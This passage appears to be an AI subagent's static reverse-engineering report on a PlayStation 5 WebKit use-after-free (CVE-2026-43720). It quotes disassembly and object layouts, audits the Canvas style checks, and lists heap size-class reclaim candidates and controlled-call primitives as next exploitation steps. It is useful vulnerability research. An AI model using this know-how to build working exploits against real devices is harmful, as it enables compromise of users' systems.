# Subagent report — CVE-2026-43720 Canvas alias: fillStyle / strokeStyle / state-stack audit

Status: **read-only static analysis.** No hardware, no console, no commit, no push.
Target: `dump/libSceNKWebKit.sprx`, PS5 14.00 WebKit (`Neko.1400`, WebKit-7616.1.27.211.1).
Source cross-check: WebKit tag `WebKit-7616.1.27.211.1` (GitHub mirror) for
`HTMLCanvasElement`, `CanvasRenderingContext2DBase`, `CanvasStyle`, `CanvasPattern`,
`CanvasGradient`, `JSDOMWrapper`, `Vector`. Binary wins in every conflict.

Segment mapping verified from the ELF program headers:

| LOAD | flags | file off | vaddr | size | rule |
|---|---|---:|---:|---:|---|
| 0 code | RX | `0x4000` | `0` | `0x2adc66e` | file = RVA + `0x4000` |
| 1 RO | R | `0x2ae4000` | `0x2ae0000` | `0x653d70` | file = RVA + `0x4000` |
| 2 RW | RW | `0x3138000` | `0x3134000` | `0x220908` | file = RVA + `0x4000` |
| 3 RW | RW | `0x335c000` | `0x3358000` | `0x110b0` | file = RVA + `0x4000` |
| 4 data | — | `0x336f9f0` | `0x33939f0` | `0x5f41c0` | file = RVA − `0x24000` |

All RVAs below are in the code LOAD unless marked RO/RW; every **file** offset
quoted below is `RVA + 0x4000` (the code/RO/RW rule). The data LOAD rule is
listed only for completeness.

Tags: **PROVEN** = re-derived from the bytes here. **INFERRED** = follows from
source + the proven parts but was not re-executed. **HYPOTHESIS** = plausible,
needs the named next check.

---

## 1. Short verdict

**The fillStyle / strokeStyle / state-stack route cannot be escalated to a
pointer or type confusion.** The 14.00 bug is a *duplicate handle*: after the
freed inner context's slot is reclaimed, the stale JS wrapper and the spray
wrapper denote **one** live `CanvasRenderingContext2D`, not two contexts and not
two types. There is therefore no second object that the alias can cross-write.
Concretely:

1. `fillStyle` / `strokeStyle` are a **tagged `CanvasStyle` variant**: an 8-byte
   payload plus an index byte at payload+8. The index values are
   `Invalid=0, Color=1, CanvasGradient=2, CanvasPattern=3, CurrentColor=4`
   (PROVEN from the `State` constructor and the setters/getters).
2. The JS→C++ setter converts the value through a generated union converter
   that first runs `JSCanvasGradient::toWrapped` and then
   `JSCanvasPattern::toWrapped` (real JSC class checks) and otherwise converts
   to `DOMString`. It can only produce tags `{String=0, Gradient=1, Pattern=2}`.
   The C++ setter maps Gradient→2 and Pattern→3 and writes payload+tag
   together. A mismatched tag is unreachable from JS.
3. The getter dispatches on the stored tag (`1→Color serializer`, `3→Pattern
   RefPtr copy`, `2→Gradient RefPtr copy`); any other tag calls
   `std::__throw_bad_variant_access` (`0x42d2a0`, RVA of the thrower). There is
   no unchecked downcast and no `std::get` on an unverified alternative.
4. The state stack cannot underflow or overflow: `restore()` returns when
   `size < 2`, and `realizeSavesLoop()` stops at `MaxSaveCount = 0x4000`. The
   stack buffer pointer (`object+0x70`) is written only by the constructor
   (`object+0x80`) and by the Vector growth paths (allocator-produced heap
   pointers); no Canvas API writes an attacker value there.
5. The root cause is lifetime, not typing: `CanvasRenderingContext` has **no
   inline refcount**; `ref()`/`deref()` forward to `m_canvas`, and the context
   itself is owned by `HTMLCanvasElement::m_context` (`element+0x100`, a
   `unique_ptr`). A JS wrapper therefore does not keep the context alive.

**One corrective finding that matters for the wider lane (allocator facts
PROVEN; foreign-reclaim consequence INFERRED, not the asked route):** in this
build `CanvasRenderingContext2D` is *not* in a per-type
IsoMalloc heap. `CanvasRenderingContext2D::create` requests `0x2c8` bytes from
generic `WTF::fastMalloc` (`0x325e70`), and the deleting destructor returns the
chunk to generic `fastFree` (`0xd6260`). The allocator is a bmalloc **size-class**
heap. `0x2c8` lands in bmalloc medium class `0x43`, which covers requests
**`0x2c1..0x300`**. So the "only same-type can reclaim" wall is a *size-class*
wall, not a type guarantee. A different WebCore C++ object of size
`0x2c1..0x300`, allocated after `getContext` returns, can reclaim the freed
context. That reopens a *different* type-confusion lane (stale
`CanvasRenderingContext2D*` → foreign object vtable / `m_canvas`), not the
fillStyle/state-stack lane. The public "TZone" result is fully consistent with
"JSC allocations live in a different heap, and the tested spray classes were the
wrong size class"; it should not be quoted as a type-level containment proof.

**Does this need CVE-2026-43720?** For fillStyle/strokeStyle/state stack: **no**.
Ordinary Canvas API behaviour has exactly the same tag and bounds checks; the
CVE adds nothing to this route. The UAF alias is required only to keep a JS
wrapper to a freed context (the separate context-slot lane).

---

## 2. Object layout (PROVEN)

### 2.1 `HTMLCanvasElement`

| field | offset | evidence |
|---|---:|---|
| `m_context` (`std::unique_ptr<CanvasRenderingContext>`) | `+0x100` | `48 8b be 00 01 00 00` @ RVA `0x1ecece9` (load in `getContext`), `48 8b bb 00 01 00 00` / `48 89 83 00 01 00 00` @ `0x1ecf586` / `0x1ecf58d` (old/new store in `createContext2d`) |

`getContext` checks `[this+0x100]` at entry. `createContext2d` overwrites it and
then deletes the previous context through the vtable deleting destructor
(`ff 50 08` @ RVA `0x1ecf5ba`). This is the UAF write/delete pair.

### 2.2 `CanvasRenderingContext2D` allocation and size

`CanvasRenderingContext2D::create` = RVA `0x1fdd780` (file `0x1fe1780`),
identified by the `createContext2d` call at `0x1ecf12f` plus the shape below.

```
01fdd791  bf c8 02 00 00        mov  edi, 0x2c8          ; sizeof(CanvasRenderingContext2D)
01fdd79f  e8 cc 86 34 fe        call 0x325e70            ; WTF::fastMalloc / bmalloc
01fdd7a4  48 89 c7              mov  rdi, rax
01fdd7a7  4c 89 ee              mov  rsi, r13            ; CanvasBase&
01fdd7ad  e8 9e f8 ff ff        call 0x1fdd050           ; CanvasRenderingContext ctor
```

`0x325e70` is the generic fast allocator: for `size <= 0x200` it pops a
per-heap free-list entry; for larger sizes it takes the `0x325ee1` path into
`0x374270`, which for `size <= 0x8000` forwards to the medium class allocator
`0x2ab0b60`. It takes only a size. `0xd6260` is the matching generic `fastFree`
(it inspects a per-thread cache and jumps to `0x83100` for the actual free). No
type handle is passed at either site. **PROVEN: no per-type isolation for this
class.**

The constructor inlines the member initialisation into `create`:

```
01fdd7b2  498d be 80 00 00 00     lea  rdi, [r14+0x80]     ; inline State buffer
01fdd7d6  49 89 06              mov  [r14], rax          ; vptr (construction phase, 0x3186df8)
01fdd7d9  49 89 56 28           mov  [r14+0x28], rdx     ; CanvasPath vptr (phase, 0x3186ed0)
01fdd7dd  49 89 7e 70           mov  [r14+0x70], rdi     ; m_stateStack.m_buffer = self+0x80
01fdd7e1  49 89 4e 78           mov  [r14+0x78], rcx     ; 0x0000000100000001 = cap 1, size 1
01fdd7e5  e8 46 40 00 00        call 0x1fe1830           ; State::State() at obj+0x80
01fdd7ee  vmovups [r14+0x240], xmm0                     ; m_dirtyRect = 0
01fdd7f7  mov  dword [r14+0x250], 0                     ; m_unrealizedSaveCount
01fdd802  mov  [r14+0x254], r12b                        ; usesCSSCompatibilityParseMode
01fdd809  mov  byte [r14+0x255], 0                      ; usesDisplayListDrawing
01fdd811  mov  byte [r14+0x2b8], 0
01fdd819  vmovups [r14+0x258], xmm0                     ; recording ctx / supplied-colors
01fdd829  mov  rax, [r15]
01fdd82c  mov  [r14+0x2c0], rax                        ; m_settings (8 bytes)
01fdd83a  mov  [r14], rcx                             ; final primary vptr = 0x3186cf8
01fdd83d  mov  [r14+0x28], rax                        ; final CanvasPath vptr = 0x3186dd0
```

Primary/secondary vtables are stored in RW and filled by `R_X86_64_RELATIVE`
relocations; resolved via the dynamic RELA table:

| vptr slot | vtable RVA | slot 0 / slot +8 |
|---|---:|---|
| primary | `0x3186cf8` | `0x1fdda70` (complete dtor) / `0x1fdda90` (deleting dtor) |
| `CanvasPath` | `0x3186dd0` | `0x1fdda80` / `0x1fddab0` |

Deleting dtor `0x1fdda90`: `call 0x1fdd8e0` then `jmp 0xd6260` (fastFree).

### 2.3 `CanvasRenderingContext` fields

`CanvasRenderingContext::CanvasRenderingContext(CanvasBase&)` = RVA `0x1fdd050`:

```
01fdd056  lea  rax, [rip+...]        ; initial vtable 0x3186c18
01fdd061  vmovups [rdi+8], xmm0      ; zero ScriptWrappable/WeakPtr slots (+8..+0x18)
01fdd066  mov  dword [rdi+0x18], 0
01fdd072  mov  [rdi], rax
01fdd075  mov  byte [rdi+0x1c], 0
01fdd079  48 89 77 20              mov  [rdi+0x20], rsi      ; m_canvas = &CanvasBase
```
Then the `instances()` HashSet insert (lock/PRNG hash) follows.

| offset | field | note |
|---:|---|---|
| `+0x00` | primary vptr | |
| `+0x08` | `ScriptWrappable::m_wrapper` | JS wrapper backlink |
| `+0x10` | weak-ptr impl | `CanMakeWeakPtr` |
| `+0x18` | checked-ptr count (u32) | `CanMakeCheckedPtr` |
| `+0x1c` | `m_hasActiveInspectorCanvasCallTracer` (u8) | batching toggles inspector paths |
| `+0x20` | `CanvasBase& m_canvas` | **load-bearing for the alias** |
| `+0x28` | `CanvasPath` secondary vptr | |
| `+0x30` | `CanvasPath` `Path m_path` | used by `restore()` (`lea rdi,[rbx+0x30]`) |
| `+0x70` | `m_stateStack` `Vector<State,1>`: `m_buffer` | `= this+0x80` initially |
| `+0x78` | `m_capacity` (u32) | `1` |
| `+0x7c` | `m_size` (u32) | `1` |
| `+0x80` | inline `State[0]` | size `0x1c0` |
| `+0x240` | `m_dirtyRect` (`FloatRect`) | 16 bytes |
| `+0x250` | `m_unrealizedSaveCount` (u32) | `save()` bumps, `realizeSaves()` drains |
| `+0x254` | `m_usesCSSCompatibilityParseMode` | |
| `+0x255` | `m_usesDisplayListDrawing` | |
| `+0x258` | `m_recordingContext` / `m_suppliedColors` (zeroed 16 bytes) | |
| `+0x268` | `m_cachedImageData` `optional<CachedImageData>` | engaged flag at `+0x2b8` (INFERRED from the zeroing pattern) |
| `+0x2c0` | `m_settings` (8 bytes) | object ends at `+0x2c8` |

### 2.4 `State` layout (PROVEN from `State::State()` at RVA `0x1fe1830`)

`State::State()` is called with `rdi = object+0x80`. Stores observed:

```
01fe187d  c6 43 18 01                    mov byte [rbx+0x18], 1        ; strokeStyle tag = Color
01fe1885  (Color::black payload 0x11040000000000ff written at [rbx+0x10])
01fe189c  lea rdi, [rbx+0x20]
01fe18ad  c6 43 28 01                    mov byte [rbx+0x28], 1        ; fillStyle tag = Color
01fe1905  48 89 43 30                    mov [rbx+0x30], rax           ; lineWidth = 1.0
01fe1909  66 c7 43 38 00 00              mov word [rbx+0x38], 0        ; lineCap, lineJoin
01fe190f  48 89 4b 40                    mov [rbx+0x40], rcx           ; miterLimit = 10.0
01fe1913  48 c7 43 48 00 00 00 00        mov qword [rbx+0x48], 0       ; shadowOffset
01fe1922  4c 89 7b 58                    mov [rbx+0x58], r15           ; shadowColor
01fe192a  66 c7 43 68 02 01              mov word [rbx+0x68], 0x0102   ; composite / blend
01fe1930  vmovups [rbx+0x70], ymm0                                   ; transform[0..3]
01fe193d  vmovups [rbx+0x80], ymm0                                   ; transform[4..5]
01fe1945  mov byte [rbx+0xa0], 1                                    ; hasInvertibleTransform
01fe1950  vmovups [rbx+0xa8], xmm0                                   ; lineDash Vector
01fe1958  mov qword [rbx+0xb8], 0                                    ; lineDashOffset
01fe1963  mov byte [rbx+0xc0], 1                                    ; imageSmoothingEnabled
01fe196a  vmovups [rbx+0xc4], xmm1                                   ; align/baseline/direction
01fe1982  mov [rbx+0xd8], rax                                        ; unparsedFont
01fe1989  mov [rbx+0xe0], rcx                                        ; FontProxy vptr
01fe1997  call 0x1ac4f0                                              ; FontProxy / FontCascade
```

| State off | field |
|---:|---|
| `0x00` | `String unparsedStrokeColor` |
| `0x08` | `String unparsedFillColor` |
| `0x10` | `CanvasStyle strokeStyle` payload |
| `0x18` | `strokeStyle` tag |
| `0x20` | `CanvasStyle fillStyle` payload |
| `0x28` | **`fillStyle` tag** |
| `0x30` | `double lineWidth` |
| `0x38`/`0x39` | `lineCap` / `lineJoin` |
| `0x40` | `double miterLimit` |
| `0x48` | `FloatSize shadowOffset` |
| `0x50` | `float shadowBlur` |
| `0x58` | `Color shadowColor` |
| `0x60` | `double globalAlpha` |
| `0x68`/`0x69` | `globalComposite` / `globalBlend` |
| `0x70` | `AffineTransform transform` (48 bytes) |
| `0xa0` | `bool hasInvertibleTransform` |
| `0xa8` | `Vector<double> lineDash` (16 bytes: ptr/cap/size) |
| `0xb8` | `double lineDashOffset` |
| `0xc0` | `bool imageSmoothingEnabled` |
| `0xc4` | smoothing quality + text align/baseline/direction |
| `0xd8` | `String unparsedFont` |
| `0xe0` | `FontProxy` (vptr + `FontCascade`) |
| `0x1c0` | end |

Absolute in-object offsets (because the inline State is at `+0x80`):
**`fillStyle` payload `0xa0`, tag `0xa8`; `strokeStyle` payload `0x90`, tag
`0x98`; `lineWidth` `0xb0`; `m_stateStack` buffer pointer `0x70`.**

### 2.5 `CanvasStyle` (PROVEN)

`CanvasStyle` is a libc++ `std::variant<Invalid, Color, RefPtr<CanvasGradient>,
RefPtr<CanvasPattern>, CurrentColor>` with **payload first, index byte at +8**,
size 16. Evidence:

* `State::State()` writes payload at `+0x10`/`+0x20` and tag `1` at `+0x18`/`+0x28`.
* `setFillStyle(CanvasStyle)` reads `byte [rsi+8]` as the tag
  (`0f b6 46 08` @ RVA `0x1fe3623`) and then compares `1` (Color, `3c 01` via
  `cmp al,1`), `4` (CurrentColor, `3c 04` @ `0x1fe36a9`), `3` (Pattern,
  `3c 03` @ `0x1fe38ed`).
* `fillStyle()` reads the tag at `State+0x28` and dispatches `1/3/2`, else
  `bad_variant_access`.
* `CanvasStyle` constructors from `StyleVariant` map Gradient→tag 2,
  Pattern→tag 3 (see §3.2).

Color encoding observed: `Color::black = 0x11040000000000ff`,
`Color::transparentBlack = 0x1104000000000000` (low 32 bits are RGBA; high bits
are WebKit Color flags).

### 2.6 `CanvasPattern` / `CanvasGradient` (PROVEN / source)

Both are plain `RefCounted<T>` classes (no `WTF_MAKE_ISO_ALLOCATED`), so they use
the same generic fast allocator and carry an intrusive refcount at `+0`.

| type | offset | field | evidence |
|---|---:|---|---|
| `CanvasPattern` | `+0x00` | refcount | `mov eax,[rdi]; dec eax` / `mov [rdi],eax` in the `checkOrigin` temporary release @ `0x1fe396e`; `inc dword [rdi]` when copying the `RefPtr` @ `0x1fe38fd` |
| | `+0x08` | `Ref<Pattern> m_pattern` | `mov r15,[rdi+8]; mov qword [rdi+8],0` @ `0x1fe3978` |
| | `+0x10` | `bool m_originClean` | `cmp byte [rdi+0x10],0` @ `0x1fe395d` |
| `CanvasGradient` | `+0x00` | refcount | same `RefPtr` copy path (tag 2) |
| | `+0x08` | `Ref<Gradient> m_gradient` | `applyFillColor` tag-2 handler: `mov rax,[r15]; mov rax,[rax+8]` then thread-safe `Gradient` refcount at `[m_gradient+8]` `0x1fe3bec` |
| | `+0x10` | `WeakPtr<CanvasRenderingContext> m_context` | source |

`CanvasRenderingContext` itself has **no refcount**: `ref()`/`deref()` call
`m_canvas.refCanvasBase()`/`derefCanvasBase()` (source), and the only owner is
the element's `unique_ptr` at `+0x100`. This is why a live JS wrapper does not
keep the context alive and why the CVE frees it.

---

## 3. Setter / getter / downcast audit

### 3.1 The vulnerable `getContext` path (PROVEN)

`HTMLCanvasElement::getContext(JSC::JSGlobalObject&, const String&,
FixedVector<...>&&)` = RVA `0x1ececc0` (file `0x1ed2cc0`). The JS binding
`jsHTMLCanvasElementPrototypeFunctionGetContext` calls it at `0x1ececc0`
(from the binding body at `0x135f0d0`, call site `0x135f243`).

```
01ecece9  48 8b be 00 01 00 00   mov rdi, [rsi+0x100]      ; m_context (this = rsi)
01ececf0  48 85 ff               test rdi, rdi
01ececf3  74 4e                  je   ...                  ; null -> create path
        ; non-null path: isPlaceholder / is2d / isBitmapRenderer / ...
01eced43  mov rdi, [r15]                                    ; contextId String
01eced49  lea rsi, "2d" ; edx=2 ; call 0x1b0340             ; is2dType
01eced5f  je 0x1ecee4f                                     ; not "2d"
01ecf0fc  e8 ef 35 2c ff         call 0x11926f0            ; convert<IDLDictionary<
                                                            ;   CanvasRenderingContext2DSettings>>
01ecf12f  e8 9c 03 00 00         call 0x1ecf4d0            ; createContext2d  (NO m_context re-check)
```

`convert<IDLDictionary<CanvasRenderingContext2DSettings>>` = RVA `0x11926f0`
(file `0x11966f0`). It reads the `desynchronized` member and performs a normal
JSC property get, which executes the user getter:

```
01192882  48 8d 35 46 52 e0 01   lea rsi, "desynchronized"
01192892  e8 a9 a3 01 ff         call 0x1acc40             ; intern Identifier
011928a4  e8 f7 dc 6c ff         call 0x8605a0             ; JSC property get -> user getter
```

The getter re-enters `getContext`; the inner call sees `m_context == null` and
creates context **A**. The outer call then reaches `createContext2d` without
re-checking `m_context`, and `createContext2d` = RVA `0x1ecf4d0`
(file `0x1ed34d0`) overwrites and deletes A:

```
01ecf56f  mov rdx, r14              ; &settings
01ecf575  call 0x1fdd780           ; CanvasRenderingContext2D::create -> B (+0x2c8 alloc)
01ecf586  48 8b bb 00 01 00 00   mov rdi, [rbx+0x100]      ; old = A
01ecf58d  48 89 83 00 01 00 00   mov [rbx+0x100], rax      ; m_context = B
01ecf594  48 85 ff               test rdi, rdi
01ecf597  74 44                  je ...
01ecf599  48 8b 07               mov rax, [rdi]            ; A->vptr
01ecf5ba  ff 50 08               call qword ptr [rax+8]    ; A->deleting dtor -> fastFree
```

**Note the ordering:** B is allocated *before* A is freed, so A's chunk is not
stolen by B; it is returned to class `0x43`, where later same-class allocations
can reclaim it (the exact reuse order follows bmalloc's free-list policy, not a
guaranteed LIFO — this is why the public PoC sprays many contexts).

### 3.2 JS value → `StyleVariant` (PROVEN class checks)

The generated union converter for `(DOMString or CanvasGradient or
CanvasPattern)` is RVA `0x11afae0` (file `0x11b3ae0`), reached from the
`fillStyle`/`strokeStyle` setters:

```
011afb0e  e8 0d e0 fd ff   call 0x118db20    ; JSCanvasGradient::toWrapped(global, value)
011afb18  b1 01            mov  cl, 1        ; StyleVariant Gradient
011afb1c  ...              (no gradient)
011afb23  e8 e8 f4 fd ff   call 0x118f010    ; JSCanvasPattern::toWrapped(global, value)
011afb2d  b1 02            mov  cl, 2        ; StyleVariant Pattern
011afb2f  ff 00            inc dword [rax]   ; refcount++ on the *returned C++ object*
011afb34  48 89 03         mov [rbx], rax    ; payload
011afb37  88 4b 08         mov [rbx+8], cl   ; tag
        ; fallback: WebCore::convert<DOMString> -> tag 0
```

The class check is a real JSC dynamic-type check, not a pointer cast
(`JSCanvasGradient::toWrapped`, RVA `0x118db20`, file `0x1191b20`):

```
0118db20  48 b8 02 00 00 00 00 00 fe ff   movabs rax, 0xfffe000000000002
0118db2a  48 85 c6                        test rsi, rax     ; must be a cell
0118db2d  75 39                           jne  -> return null
0118db2f  8b 06                           mov eax, [rsi]    ; StructureID
0118db31  and eax, 0x7fffffe              ; method-table index
0118db3d  mov rax, [rcx+rax+0x50]         ; ClassInfo / method table
0118db42  lea rcx, [rip+0x212e7f7]        ; expected ClassInfo
0118db49  cmp rax, rcx
        ; walk [classInfo+8] parent chain, then:
0118db63  48 8b 46 18                     mov rax, [rsi+0x18]  ; wrapped C++ pointer
0118db68  31 c0                           xor eax, eax         ; no match
```

So the only values that can become pointer payloads are genuine
`JSCanvasGradient`/`JSCanvasPattern` wrappers; everything else is a string.

### 3.3 `setFillStyle(StyleVariant&&)` → `CanvasStyle` mapping (PROVEN)

RVA `0x1ff19e0` (file `0x1ff59e0`). It reads the `StyleVariant` tag at
`[rsi+8]` and switches:

* tag `0` (String) → tail-call `0x1fe8210` = `setFillColor(const String&)`.
* tag `1` (Gradient) → build `CanvasStyle` with payload = RefPtr and **tag 2**,
  then call `0x1fe3600` = `setFillStyle(CanvasStyle)`.
* tag `2` (Pattern) → build `CanvasStyle` with **tag 3**, same call.
* any other tag → `bad_variant_access`.

The `CanvasStyle` construction is at `0x1ff1a3f`-`0x1ff1a60`:
`[rbp-0x28]=RefPtr`, `[rbp-0x20]=3` (Pattern) / `2` (Gradient).

`strokeStyle` is symmetric: getter `0x1ff17b0`, union setter `0x1ff1850`,
`setStrokeStyle(CanvasStyle)` = `0x1fe2c10`, `setStrokeColor(String)` =
`0x1fe7710` (tail jump at `0x1ff18a5`).

### 3.4 `setFillStyle(CanvasStyle)` — the write (PROVEN)

RVA `0x1fe3600` (file `0x1fe7600`). Load-bearing bytes:

```
01fe3623  0f b6 46 08               movzx eax, byte [rsi+8]      ; style tag
01fe3627  84 c0                     test al, al
01fe3629  0f 84 5c 07 00 00         je   0x1fe3d8b               ; if (!isValid()) return
01fe3650  8b 53 7c                  mov  edx, [rbx+0x7c]         ; m_stateStack.m_size
01fe366e  48 69 d2 c0 01 00 00      imul rdx, rdx, 0x1c0         ; sizeof(State)
01fe3675  80 bc 16 68 fe ff ff 01   cmp  byte [rsi+rdx-0x198], 1 ; state().fillStyle tag == Color
01fe36a9  3c 04                     cmp  al, 4                   ; CurrentColor
01fe38ed  3c 03                     cmp  al, 3                   ; Pattern -> checkOrigin
01fe39c7  e8 64 b1 ff ff            call 0x1fdeb30              ; realizeSaves()
01fe39e0  8b 43 7c                  mov  eax, [rbx+0x7c]         ; size
01fe39f4  4c 69 f0 c0 01 00 00      imul r14, rax, 0x1c0
01fe3a04  4f 8d bc 35 60 fe ff ff   lea  r15, [r13+r14-0x1a0]    ; &state.fillStyle (State+0x20)
01fe3a13  e8 f8 27 01 00            call 0x1ff6210              ; variant assign (payload+tag)
01fe3a5f  48 8b 7b 20               mov  rdi, [rbx+0x20]         ; m_canvas
        ; ... tag-switch in applyFillColor (jump table 0x3121bbc; tag >4 -> bad_variant_access)
```

Semantics (matching source): reject invalid; colour fast-path; convert
CurrentColor to a concrete `Color`; `checkOrigin(pattern)` for tag 3; realise
pending saves; copy the *whole* 16-byte tagged `CanvasStyle` into
`State.fillStyle`; apply it to the `GraphicsContext`; optionally add the colour
to `m_suppliedColors`. Every branch writes a tag that matches its payload.

### 3.5 `fillStyle()` getter — the read (PROVEN)

RVA `0x1ff1940` (file `0x1ff5940`):

```
01ff195a  8b 46 7c                  mov  eax, [rsi+0x7c]         ; m_stateStack.m_size
01ff1962  48 8b 4e 70               mov  rcx, [rsi+0x70]         ; m_buffer
01ff1966  48 69 c0 c0 01 00 00      imul rax, rax, 0x1c0         ; State size
01ff1975  0f b6 84 01 68 fe ff ff   movzx eax, byte [rcx+rax-0x198] ; state.fillStyle tag (State+0x28)
01ff197d  83 f8 01                  cmp  eax, 1                  ; Color
01ff1982  83 f8 03                  cmp  eax, 3                  ; Pattern
01ff1987  83 f8 02                  cmp  eax, 2                  ; Gradient
01ff1994  ff 00                     inc  dword [rax]             ; RefPtr copy (gradient, tag 2)
01ff19a5  ff 00                     inc  dword [rax]             ; RefPtr copy (pattern, tag 3)
01ff19c8  e8 d3 b8 43 fe            call 0x42d2a0               ; std::__throw_bad_variant_access
```

The returned `StyleVariant` uses `0=String, 1=Gradient, 2=Pattern`; the JS
binding converts it back to a string or a `CanvasGradient`/`CanvasPattern`
wrapper. Invalid/CurrentColor tags can never be stored (see §3.4), so the
throw path is unreachable from ordinary Canvas use.

### 3.6 Downcast / CFI summary

| path | check | result |
|---|---|---|
| JS value → gradient/pattern pointer | `JSCanvasGradient::toWrapped` / `JSCanvasPattern::toWrapped` structure checks (`0x118db20`, `0x118f010`) | untyped values cannot enter the pointer alternative |
| `CanvasStyle` → gradient/pattern | `std::holds_alternative` then `std::get` (inlined in `canvasGradient()`/`canvasPattern()`) | tag must match; wrong tag → `bad_variant_access` |
| colour getter | `std::get<Color>` after the `tag==1` branch | wrong tag → `bad_variant_access` |
| C++ CFI | none involved | these are ordinary virtual/inline C++ calls; no cross-type downcast is reachable |

There is no unchecked `downcast<CanvasGradient>`/`downcast<CanvasPattern>` on
the style path, and no CFI check is needed because the tag is authoritative.

---

## 4. Can the alias overwrite a pointer? What is the strongest primitive?

**Through fillStyle/strokeStyle: it *writes* a pointer field, but never an
attacker-chosen one.** `state.fillStyle`/`state.strokeStyle` payloads are at
object `0xa0`/`0x90`; tags at `0xa8`/`0x98`. A setter call with a gradient or
pattern writes a live `CanvasGradient*`/`CanvasPattern*` (refcounted) and the
matching tag `2`/`3`. A string is parsed to a `Color` (tag `1`) or a
`CurrentColor` that is converted to a `Color` before storage; tag `0` (Invalid)
is never stored. None of these carry an attacker-controlled pointer. Because
both the script wrapper and the spray wrapper denote the **same** C++ object,
there is no second context whose state could be written with a mismatched tag.
Result: **no leak, no arbitrary read, no arbitrary write, no controlled call**
from the style API.

**Through the state stack:** `m_stateStack.m_buffer` (`object+0x70`) is the one
pointer whose corruption would be catastrophic (it would redirect `state()` to
attacker memory). It is written only by:

* the constructor (`mov [r14+0x70], r14+0x80`);
* `Vector::expandCapacity`/`reserveCapacity` during `realizeSaves()` (writes an
  allocator-returned pointer, `0x1ff6ea0`/`0x1ff6c70`);
* `reset()`/`resize(1)` restoration of the inline buffer.

No Canvas API accepts a pointer/address from JS, so none of these can be
steered.

**The surviving pointer primitives are consequences of the lifetime bug, not of
the style API** (INFERRED, separate lane):

1. **Stale-context vtable dispatch.** After the C++ context is freed, any call
   through the stale wrapper enters `CanvasRenderingContext2D` methods with
   `this` = freed chunk. The first virtual call (e.g. `isPlaceholder()` /
   `is2d()` / `drawingContext()`) loads `[this]` and dispatches. If the chunk
   has been reclaimed by a foreign WebCore object, this is a type confusion with
   a foreign vtable slot and `this` — the classic controlled-call shape.
2. **Stale `m_canvas` deref.** `CanvasRenderingContext::deref()` (called by the
   JSDOM wrapper's `Ref` destructor on GC) loads `[this+0x20]` and calls
   `derefCanvasBase()` through its vtable. If `+0x20` is foreign data, this is a
   virtual call + refcount decrement at an attacker-influenced pointer.
3. **Stale inline-State refcount increment.** If the chunk is *not* reused, the
   inline `State` survives in the freed chunk. `inner.fillStyle` then reads the
   old tag/payload and, for tag 2/3, does `inc dword [payload]` on the stale
   `CanvasGradient*`/`CanvasPattern*`. If that pointer's object was already
   freed and reclaimed by a foreign object, this is a 32-bit increment at a
   displaced address. This is a refcount/UAF primitive, not a style-type
   confusion.

None of these are reachable through the *tagged* style checks; they need the
context chunk to be freed and either reused (1, 2) or stale (3). They are named
here because they are the real reason the CVE still matters, and because they
change the "same-type only" conclusion (§5).

---

## 5. The allocator correction (why "same-type only" is a size-class statement)

`CanvasRenderingContext2D::create` allocates `0x2c8` with `fastMalloc`
(`0x325e70`) and the deleting destructor frees with `fastFree` (`0xd6260`)
(§2.2). The medium allocator at `0x2ab0b60` computes the class index from
`size`; evaluating it gives:

| request | class | bucket |
|---:|---:|---|
| `0x281..0x2c0` | `0x42` | 64-byte bucket |
| **`0x2c1..0x300`** | **`0x43`** | **64-byte bucket; contains `0x2c8`** |
| `0x301..0x340` | `0x44` | next bucket |

So **any** WebCore `fastMalloc` object whose requested size is in
`0x2c1..0x300` can reclaim the freed context. A census of immediate-size
`mov edi, imm; call 0x325e70` sites finds at least 13 sites in that bucket,
including the context itself:

| site RVA | size | note |
|---:|---:|---|
| `0x198de2` | `0x2e0` | |
| `0x41e7eb` | `0x2d0` | |
| `0x43c7f4` | `0x300` | |
| `0x5e2323` | `0x2c8` | URL-scheme factory **`0x5e22d0`** reads `"data"`/`"ftp"` |
| `0x5e5c17` | `0x2c8` | URL-scheme factory **`0x5e55c0`** reads `"blob"` |
| `0x5f2896` | `0x2f8` | |
| `0x9f1841` | `0x2e8` | JSC bytecode-compiler strings |
| `0xc5e0bb` | `0x2e8` | JSC bytecode-compiler strings |
| `0xc5e3bb` | `0x2e8` | JSC bytecode-compiler strings |
| `0xc5e7eb` | `0x2e8` | JSC bytecode-compiler strings |
| `0x109283a` | `0x300` | |
| `0x1fdd791` | `0x2c8` | **the canvas context** |
| `0x25ae408` | `0x2d8` | |

The two non-context `0x2c8` factories (`0x5e22d0`, `0x5e55c0`) both call the
same constructor at `0x42dad0`, which sets a primary vtable at `0x31937b8` and a
secondary vtable at `+0x150` (`0x3193858`). The `"data"`/`"blob"`/`"ftp"` strings
place them in WebCore URL/Blob plumbing, i.e. paths reachable from JS
(`new Blob(...)`, `URL.createObjectURL`, `fetch`/XHR). Whether the specific
`0x2c8` object is allocated per call, and whether it can be timed to reclaim the
freed context, is the next static check — not a fillStyle question.

**Interpretation of the public "TZone" claim.** The public 14.00 result is that
a same-type `CanvasRenderingContext2D` spray reclaims and cross-writes, while 14
other JS-spray classes crash. That is exactly what an *untyped size-class heap*
plus a *separate JSC heap* produces: JS buffers/objects (ArrayBuffer, typed
arrays, JS objects) live in JSC's heap and cannot reclaim a WebCore chunk; the
tested DOM classes were the wrong size class, so the slot was either reused by
an unrelated same-class allocation (layout mismatch → crash) or left free. It
does **not** demonstrate that only `CanvasRenderingContext2D` can occupy the
chunk. Treat "TZone" as "different heap + size class", not "type tag".

This does not reopen the fillStyle lane (the tag checks stand regardless of what
reclaims the slot). It does reopen the **context-slot** type-confusion lane: a
foreign `0x2c1..0x300` object is misinterpreted by the stale
`CanvasRenderingContext2D*`, and its vtable/`+0x20` fields are consumed as
Canvas fields. That is the lane to pursue after this report.

---

## 6. PROVEN vs INFERRED

**PROVEN (bytes in `dump/libSceNKWebKit.sprx`):**

* `CanvasRenderingContext2D` is `0x2c8` bytes, allocated by `0x325e70` and freed
  by `0xd6260`; no type handle, no type-isolated heap.
* Object layout: `m_canvas` `+0x20`, `CanvasPath` vptr `+0x28`, `m_path` `+0x30`,
  `m_stateStack` at `+0x70` (buffer/cap/size, inline buffer `+0x80`), State size
  `0x1c0`, `fillStyle` `State+0x20/+0x28`, `strokeStyle` `State+0x10/+0x18`,
  `m_unrealizedSaveCount` `+0x250`, settings `+0x2c0`.
* `CanvasStyle` is payload@+0 / tag@+8; tags `Invalid=0, Color=1, Gradient=2,
  Pattern=3, CurrentColor=4`; invalid tags call
  `std::__throw_bad_variant_access` (`0x42d2a0`).
* JS union converter runs `JSCanvasGradient::toWrapped` then
